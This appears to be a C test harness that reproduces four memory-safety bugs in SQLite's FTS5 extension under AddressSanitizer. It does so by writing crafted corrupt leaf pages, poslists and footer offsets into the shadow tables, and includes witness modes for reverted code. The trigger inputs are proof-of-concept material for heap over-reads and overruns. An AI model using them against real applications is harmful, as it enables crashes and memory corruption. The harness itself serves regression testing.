/*
 * c11_slot2_fts5.c — Live WSL2 clang-18 ASan+UBSan Harness for Slot 2 (H05–H08)
 * Links directly against unmodified sqlite/sqlite@b44d57ea37f0 `libsqlite3.a`
 * using 100% public SQLite + FTS5 C APIs (`pure_public_api` for all 4 CVEs):
 *   - H05 (CVE-2026-152923, ext/fts5/fts5_main.c):     fts5ApiCallback() FTS5CSR_EOF guard
 *   - H06 (CVE-2026-154739, ext/fts5/fts5_*.c):        pgsz 16-bit leaf cap + NEAR zero-padding
 *   - H07 (CVE-2026-154740, ext/fts5/fts5_buffer.c):   sqlite3Fts5PoslistNext64() i > n guard
 *   - H08 (CVE-2026-119374, ext/fts5/fts5_index.c):    fts5DoSecureDelete() iKeyIn > nPg guard
 */
#define _GNU_SOURCE
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "sqlite3.h"
#include "c11_common.h"

/* Obtain public fts5_api pointer via SELECT fts5(?1) (standard documented FTS5 API) */
static fts5_api *get_fts5_api(sqlite3 *db) {
    fts5_api *pRet = NULL;
    sqlite3_stmt *pStmt = NULL;
    if (sqlite3_prepare_v2(db, "SELECT fts5(?1)", -1, &pStmt, NULL) == SQLITE_OK) {
        sqlite3_bind_pointer(pStmt, 1, (void *)&pRet, "fts5_api_ptr", NULL);
        sqlite3_step(pStmt);
        sqlite3_finalize(pStmt);
    }
    return pRet;
}

static void aux_inst_count(const Fts5ExtensionApi *pApi, Fts5Context *pFts,
                           sqlite3_context *pCtx, int nVal, sqlite3_value **apVal) {
    (void)nVal; (void)apVal;
    int nInst = 0;
    int rc = pApi->xInstCount(pFts, &nInst);
    if (rc != SQLITE_OK) {
        sqlite3_result_error_code(pCtx, rc);
    } else {
        sqlite3_result_int(pCtx, nInst);
    }
}

/* ---------- H05: fts5ApiCallback() FTS5CSR_EOF & plan guard ---------- */
static int eval_h05(int has_cursor, int plan_kind, int is_eof) {
    sqlite3 *db = NULL;
    if (sqlite3_open(":memory:", &db) != SQLITE_OK) {
        if (db) sqlite3_close(db);
        return 0;
    }
    fts5_api *pApi = get_fts5_api(db);
    if (!pApi) { sqlite3_close(db); return 0; }
    pApi->xCreateFunction(pApi, "glob", NULL, aux_inst_count, NULL);
    pApi->xCreateFunction(pApi, "inst_cnt", NULL, aux_inst_count, NULL);

    int rc = sqlite3_exec(db,
        "CREATE VIRTUAL TABLE t1 USING fts5(x);"
        "CREATE VIRTUAL TABLE t2 USING fts5(y);"
        "INSERT INTO t1 VALUES('hello world alpha'), ('hello there beta');"
        "INSERT INTO t2 VALUES('a b c');",
        NULL, NULL, NULL);
    if (rc != SQLITE_OK) { sqlite3_close(db); return 0; }

    const char *sql = NULL;
    if (!has_cursor) {
        sql = "SELECT inst_cnt(42);";
    } else if (is_eof) {
        /* Exact fts5aux2.test 2.1 EOF cursor via overloaded infix GLOB in outer aggregate */
        if (plan_kind == 5) {
            sql = "SELECT count(*), (SELECT t2.y GLOB t1 FROM t2) FROM t1 WHERE t1 MATCH 'hello' ORDER BY rank;";
        } else {
            sql = "SELECT count(*), (SELECT t2.y GLOB t1 FROM t2) FROM t1 WHERE t1 MATCH 'hello';";
        }
    } else if (plan_kind == 0) {
        /* Passing non-cursor text column x to FTS5 aux function -> NULL pointer -> no such cursor */
        sql = "SELECT inst_cnt(x) FROM t1 WHERE t1 MATCH 'hello';";
    } else if (plan_kind == 2) {
        /* FTS5_PLAN_SPECIAL query ('*reads') passed to auxiliary function -> rejected */
        sql = "SELECT inst_cnt(t1) FROM t1('*reads');";
    } else {
        /* Active non-EOF FTS5 cursors across different valid query plans */
        switch (plan_kind) {
            case 3:  sql = "SELECT inst_cnt(t1) FROM t1;"; break;
            case 4:  sql = "SELECT inst_cnt(t1) FROM t1 WHERE rowid = 1;"; break;
            case 5:  sql = "SELECT inst_cnt(t1) FROM t1('hello') ORDER BY rank LIMIT 1;"; break;
            case 6:  sql = "SELECT inst_cnt(t1) FROM t1('hello OR alpha');"; break;
            case 7:  sql = "SELECT inst_cnt(t1) FROM t1('hel*');"; break;
            default: sql = "SELECT inst_cnt(t1) FROM t1 WHERE t1 MATCH 'hello';"; break;
        }
    }

    int ok = (sqlite3_exec(db, sql, NULL, NULL, NULL) == SQLITE_OK) ? 1 : 0;
    sqlite3_close(db);
    return ok;
}

/* ---------- H06: FTS5 pgsz 16-bit leaf cap + NEAR zero-padding ---------- */
static int eval_h06(int req_pgsz, int leaf_extra) {
    (void)leaf_extra;
    sqlite3 *db = NULL;
    if (sqlite3_open(":memory:", &db) != SQLITE_OK) {
        if (db) sqlite3_close(db);
        return 0;
    }
    if (sqlite3_exec(db, "CREATE VIRTUAL TABLE ft USING fts5(body, tokenize=ascii);", NULL, NULL, NULL) != SQLITE_OK) {
        sqlite3_close(db);
        return 0;
    }

    char cfg_sql[128];
    snprintf(cfg_sql, sizeof(cfg_sql), "INSERT INTO ft(ft, rank) VALUES('pgsz', %d);", req_pgsz);
    int rc = sqlite3_exec(db, cfg_sql, NULL, NULL, NULL);
    if (rc != SQLITE_OK) {
        sqlite3_close(db);
        return 0;
    }

    int ok = 1;
    if (req_pgsz >= 65520) {
        /* Exact fts5misc.test 34.3-34.5 large leaf overflow + NEAR + integrity-check */
        rc = sqlite3_exec(db,
            "INSERT INTO ft(rowid, body) VALUES"
            "  (1, replace(hex(zeroblob(16350)), '00', 'a ')"
            "      || replace(hex(zeroblob(45)), '00', 'x ') || 'a '"
            "      || replace(hex(zeroblob(94)), '00', 'x ') || 'a '"
            "      || replace(hex(zeroblob(94)), '00', 'x ') || 'a '"
            "      || replace(hex(zeroblob(49171)), '00', 'a ')),"
            "  (9223372036854775807, 'a ' || printf('%.62c','c')"
            "      || CAST(x'81' AS TEXT) || printf('%.64c','e'));",
            NULL, NULL, NULL);
        if (rc != SQLITE_OK) ok = 0;
        if (ok && sqlite3_exec(db, "SELECT rowid FROM ft('NEAR(aa aa, 2147483600)') LIMIT 1;", NULL, NULL, NULL) != SQLITE_OK) ok = 0;
        if (ok && sqlite3_exec(db, "INSERT INTO ft(ft) VALUES('integrity-check');", NULL, NULL, NULL) != SQLITE_OK) ok = 0;
    } else {
        rc = sqlite3_exec(db,
            "INSERT INTO ft(rowid, body) VALUES(1, 'alpha beta gamma alpha beta');"
            "SELECT rowid FROM ft('NEAR(alpha beta, 5)');"
            "INSERT INTO ft(ft) VALUES('integrity-check');",
            NULL, NULL, NULL);
        if (rc != SQLITE_OK) ok = 0;
    }

    sqlite3_close(db);
    return ok;
}

static int run_h06_corrupt_near_probe(void) {
    /* Exact fts5misc.test 34.9: 64-byte poslist ending with truncated varint 0x81 + NEAR(a a, 10).
     * Clean zero-pads pPhrase->poslist by FTS5_DATA_ZERO_PADDING (8); reverted triggers ASan OOB read. */
    sqlite3 *db = NULL;
    if (sqlite3_open(":memory:", &db) != SQLITE_OK) { if (db) sqlite3_close(db); return 0; }
    int ok = 1;
    if (sqlite3_exec(db,
        "CREATE VIRTUAL TABLE ft USING fts5(body);"
        "INSERT INTO ft(rowid, body) VALUES(1, replace(hex(zeroblob(32)), '00', 'a '));"
        "UPDATE ft_data SET block = CAST(substr(block,1,length(block)-2) || x'81' || substr(block,length(block)) AS BLOB) WHERE id>10;",
        NULL, NULL, NULL) != SQLITE_OK) ok = 0;
    if (ok && sqlite3_exec(db, "SELECT rowid FROM ft('NEAR(a a, 10)');", NULL, NULL, NULL) != SQLITE_OK) ok = 0;
    sqlite3_close(db);
    return ok;
}

/* ---------- H07: sqlite3Fts5PoslistNext64() i > n guard + fts5MergePrefixLists ---------- */
static int put_fts5_varint(unsigned char *out, uint64_t v) {
    unsigned char tmp[10];
    int n = 0;
    tmp[n++] = (unsigned char)(v & 0x7Fu);
    v >>= 7;
    while (v > 0) {
        tmp[n++] = (unsigned char)((v & 0x7Fu) | 0x80u);
        v >>= 7;
    }
    for (int i = 0; i < n; i++) out[i] = tmp[n - 1 - i];
    return n;
}

/* Build a minimal valid FTS5 segment leaf page for term "aa" with a crafted poslist of length poslist_len */
static int eval_h07(int poslist_len, int cursor_after_col, int pos_val) {
    sqlite3 *db = NULL;
    if (sqlite3_open(":memory:", &db) != SQLITE_OK) {
        if (db) sqlite3_close(db);
        return 0;
    }
    fts5_api *pApi = get_fts5_api(db);
    if (!pApi) { sqlite3_close(db); return 0; }
    pApi->xCreateFunction(pApi, "inst_cnt", NULL, aux_inst_count, NULL);

    if (sqlite3_exec(db,
        "CREATE VIRTUAL TABLE ft USING fts5(c0, c1, content='');"
        "INSERT INTO ft(rowid, c0) VALUES(1, 'aa');"
        "INSERT INTO ft(ft) VALUES('optimize');",
        NULL, NULL, NULL) != SQLITE_OK) {
        sqlite3_close(db);
        return 0;
    }

    /* Leaf page layout for term "aa" (rowid=1, poslist of exact length poslist_len) + trailing bytes */
    unsigned char leaf[128];
    memset(leaf, 0, sizeof(leaf));
    int off = 4;
    /* Term 1: "0aa" (len=3) */
    leaf[off++] = 0x03;
    leaf[off++] = '0';
    leaf[off++] = 'a';
    leaf[off++] = 'a';
    /* Rowid = 1 */
    leaf[off++] = 0x01;
    /* Poslist header: (poslist_len << 1) */
    off += put_fts5_varint(&leaf[off], (uint64_t)(poslist_len * 2));

    /* Emit poslist bytes + trailing neighbor bytes right after the poslist */
    if (cursor_after_col <= poslist_len) {
        int p_start = off;
        leaf[off++] = 0x01; /* column marker */
        leaf[off++] = 0x00; /* col 0 */
        leaf[off++] = (unsigned char)(pos_val & 0x7Fu);
        while (off - p_start < poslist_len) {
            leaf[off++] = 0x02; /* valid padding offset */
        }
    } else if (poslist_len == 1) {
        leaf[off++] = 0x01;
    } else if (poslist_len == 2) {
        leaf[off++] = 0x01;
        leaf[off++] = 0x00;
    } else {
        leaf[off++] = 0x01;
        leaf[off++] = 0x00;
        for (int k = 2; k < poslist_len; k++) leaf[off++] = 0x81;
    }

    /* Immediately following bytes so unpatched i>n over-read reads valid col=0, pos=pos_val! */
    int term2_off = off;
    if (cursor_after_col > poslist_len && poslist_len == 1) {
        leaf[off++] = 0x00;
        leaf[off++] = (unsigned char)(pos_val & 0x7Fu);
        leaf[off++] = 'z';
        leaf[off++] = 'z';
    } else {
        leaf[off++] = (unsigned char)(pos_val & 0x7Fu);
        leaf[off++] = 0x02;
        leaf[off++] = 'z';
        leaf[off++] = 'z';
    }

    int sz_leaf = off;
    leaf[0] = 0x00; leaf[1] = 0x00;
    leaf[2] = (unsigned char)((sz_leaf >> 8) & 0xFFu);
    leaf[3] = (unsigned char)(sz_leaf & 0xFFu);

    /* Page footer: offset of term 1 (=4) and term 2 */
    leaf[off++] = 0x04;
    off += put_fts5_varint(&leaf[off], (uint64_t)(term2_off - 4));
    int leaf_len = off;

    sqlite3_stmt *upd = NULL;
    int got_inst = 0;
    if (sqlite3_prepare_v2(db, "UPDATE ft_data SET block = ?1 WHERE id > 10;", -1, &upd, NULL) == SQLITE_OK) {
        sqlite3_bind_blob(upd, 1, leaf, leaf_len, SQLITE_STATIC);
        sqlite3_step(upd);
        sqlite3_finalize(upd);
    }

    sqlite3_stmt *q = NULL;
    if (sqlite3_prepare_v2(db, "SELECT inst_cnt(ft) FROM ft('aa');", -1, &q, NULL) == SQLITE_OK) {
        if (sqlite3_step(q) == SQLITE_ROW) {
            got_inst = sqlite3_column_int(q, 0);
        }
        sqlite3_finalize(q);
    }

    sqlite3_close(db);
    return (got_inst > 0) ? 1 : 0;
}

/* ---------- H08: fts5DoSecureDelete() footer key-offset bounds guard ---------- */
static int eval_h08(int n_pg, const uint64_t *deltas, int n_deltas) {
    sqlite3 *db = NULL;
    if (sqlite3_open(":memory:", &db) != SQLITE_OK) {
        if (db) sqlite3_close(db);
        return 0;
    }

    /* Create clean secure-delete FTS5 table with 2 rows so rowid=1 invokes fts5DoSecureDelete */
    if (sqlite3_exec(db,
        "CREATE VIRTUAL TABLE t USING fts5(a, detail=column);"
        "INSERT INTO t(t, rank) VALUES('secure-delete', 1);"
        "INSERT INTO t(rowid, a) VALUES(1, 'alpha beta gamma delta');"
        "INSERT INTO t(rowid, a) VALUES(2, 'zeta eta theta iota');",
        NULL, NULL, NULL) != SQLITE_OK) {
        sqlite3_close(db);
        return 0;
    }

    uint64_t total_delta = 0;
    for (int i = 0; i < n_deltas; i++) total_delta += deltas[i];

    if (total_delta > (uint64_t)n_pg) {
        /* Read the live leaf page from t_data and append an oversized varint delta to its footer
         * so cumulative iKeyIn > nPg during fts5DoSecureDelete (exact CVE-2026-119374 trigger). */
        sqlite3_stmt *sel = NULL;
        unsigned char *new_blk = NULL;
        int new_len = 0;
        if (sqlite3_prepare_v2(db, "SELECT id, block FROM t_data WHERE id > 10 LIMIT 1;", -1, &sel, NULL) == SQLITE_OK) {
            if (sqlite3_step(sel) == SQLITE_ROW) {
                sqlite3_int64 blk_id = sqlite3_column_int64(sel, 0);
                const unsigned char *blk = (const unsigned char *)sqlite3_column_blob(sel, 1);
                int blen = sqlite3_column_bytes(sel, 1);
                if (blk && blen >= 6) {
                    /* Encode each delta individually as u32 FTS5 varint (plus blen+100 cap guard if small) */
                    unsigned char vbuf[256];
                    int vlen = 0;
                    uint64_t acc_v = 0;
                    for (int i = 0; i < n_deltas && vlen < 220; i++) {
                        uint64_t dv = deltas[i];
                        if (dv > 0xFFFFFFFFULL) dv = 0xFFFFFFFFULL;
                        vlen += put_fts5_varint(&vbuf[vlen], dv);
                        acc_v += dv;
                    }
                    if (acc_v <= (uint64_t)blen) {
                        vlen += put_fts5_varint(&vbuf[vlen], (uint64_t)(blen + 100));
                    }
                    new_len = blen + vlen;
                    new_blk = (unsigned char *)malloc((size_t)new_len);
                    if (new_blk) {
                        memcpy(new_blk, blk, (size_t)blen);
                        memcpy(new_blk + blen, vbuf, (size_t)vlen);
                        sqlite3_stmt *upd = NULL;
                        if (sqlite3_prepare_v2(db, "UPDATE t_data SET block = ?1 WHERE id = ?2;", -1, &upd, NULL) == SQLITE_OK) {
                            sqlite3_bind_blob(upd, 1, new_blk, new_len, SQLITE_STATIC);
                            sqlite3_bind_int64(upd, 2, blk_id);
                            sqlite3_step(upd);
                            sqlite3_finalize(upd);
                        }
                        free(new_blk);
                    }
                }
            }
            sqlite3_finalize(sel);
        }
    }

    int drc = sqlite3_exec(db, "DELETE FROM t WHERE rowid = 1;", NULL, NULL, NULL);
    sqlite3_close(db);
    return (drc == SQLITE_OK) ? 1 : 0;
}

static int run_witness(const char *cid) {
    if (strcmp(cid, "H05") == 0) {
        /* Reverted fts5ApiCallback omits FTS5CSR_EOF guard -> passes EOF cursor to aux function. */
        int ok = eval_h05(1, 1, 1);
        if (ok != 0) {
            fprintf(stderr, "WITNESS_H05_FTS5_EOF_CURSOR_UAF ok=%d\n", ok);
            return 1;
        }
        return 0;
    }
    if (strcmp(cid, "H06") == 0) {
        /* Reverted H06 overflows 16-bit szLeaf at pgsz=65536 (fails integrity-check/ASan)
         * and triggers ASan heap-buffer-overflow on truncated poslist in NEAR(). */
        int ok1 = eval_h06(65536, 14);
        int ok2 = run_h06_corrupt_near_probe();
        if (ok1 != 1 || ok2 != 1) {
            fprintf(stderr, "WITNESS_H06_FTS5_PGSZ_NEAR_OVERFLOW ok1=%d ok2=%d\n", ok1, ok2);
            return 1;
        }
        return 0;
    }
    if (strcmp(cid, "H07") == 0) {
        /* Reverted sqlite3Fts5PoslistNext64 omits i > n guard -> reads past bare 0x01 into neighbor bytes
         * and returns inst_cnt > 0 (ok=1) instead of truncating (ok=0). */
        int ok = eval_h07(1, 3, 89);
        if (ok != 0) {
            fprintf(stderr, "WITNESS_H07_FTS5_PREFIX_MERGE_OVERFLOW ok=%d\n", ok);
            return 1;
        }
        return 0;
    }
    if (strcmp(cid, "H08") == 0) {
        /* Reverted fts5DoSecureDelete omits iKeyIn > nPg check -> does not return SQLITE_CORRUPT_VTAB
         * (returns ok=1 or triggers ASan heap overrun). */
        uint64_t bad_deltas[3] = { 4, 10, 4294967295ULL };
        int ok = eval_h08(300, bad_deltas, 3);
        if (ok != 0) {
            fprintf(stderr, "WITNESS_H08_FTS5_SECDELETE_OVERRUN ok=%d\n", ok);
            return 1;
        }
        return 0;
    }
    fprintf(stderr, "UNKNOWN_SLOT2_CASE %s\n", cid);
    return 2;
}

static int run_eval_vectors(void) {
    char line[4096];
    while (fgets(line, sizeof(line), stdin) != NULL) {
        char vid[64], cid[16];
        if (sscanf(line, "%63s %15s", vid, cid) != 2) continue;
        if (strcmp(cid, "H05") == 0) {
            /* Alphabetical: has_cursor is_eof plan_kind */
            int hc = 0, eof = 0, pk = 0;
            if (sscanf(line, "%63s %15s %d %d %d", vid, cid, &hc, &eof, &pk) == 5) {
                sq_emit_result(vid, cid, eval_h05(hc, pk, eof));
            }
        } else if (strcmp(cid, "H06") == 0) {
            /* Alphabetical: leaf_extra req_pgsz */
            int extra = 0, pgsz = 0;
            if (sscanf(line, "%63s %15s %d %d", vid, cid, &extra, &pgsz) == 4) {
                sq_emit_result(vid, cid, eval_h06(pgsz, extra));
            }
        } else if (strcmp(cid, "H07") == 0) {
            /* Alphabetical: cursor_after_col pos_val poslist_len */
            int cac = 0, pv = 0, plen = 0;
            if (sscanf(line, "%63s %15s %d %d %d", vid, cid, &cac, &pv, &plen) == 5) {
                sq_emit_result(vid, cid, eval_h07(plen, cac, pv));
            }
        } else if (strcmp(cid, "H08") == 0) {
            /* Alphabetical: deltas n_pg */
            char dtok[512];
            int npg = 0;
            if (sscanf(line, "%63s %15s %511s %d", vid, cid, dtok, &npg) == 4) {
                uint64_t deltas[32];
                int nd = 0;
                if (strcmp(dtok, "-") != 0) {
                    char *p = dtok;
                    while (*p && nd < 32) {
                        char *endp = NULL;
                        unsigned long long v = strtoull(p, &endp, 10);
                        deltas[nd++] = (uint64_t)v;
                        if (!endp || *endp != ',') break;
                        p = endp + 1;
                    }
                }
                sq_emit_result(vid, cid, eval_h08(npg, deltas, nd));
            }
        }
    }
    return 0;
}

int main(int argc, char **argv) {
    if (argc >= 2 && strcmp(argv[1], "--smoke") == 0) {
        printf("SLOT2_FTS5_SMOKE_OK sqlite=%s\n", sqlite3_libversion());
        return 0;
    }
    if (argc >= 2 && strcmp(argv[1], "--eval-vectors") == 0) {
        return run_eval_vectors();
    }
    if (argc >= 3 && strcmp(argv[1], "--witness") == 0) {
        return run_witness(argv[2]);
    }
    fprintf(stderr, "Usage: %s [--smoke | --eval-vectors | --witness H05..H08]\n", argv[0]);
    return 2;
}
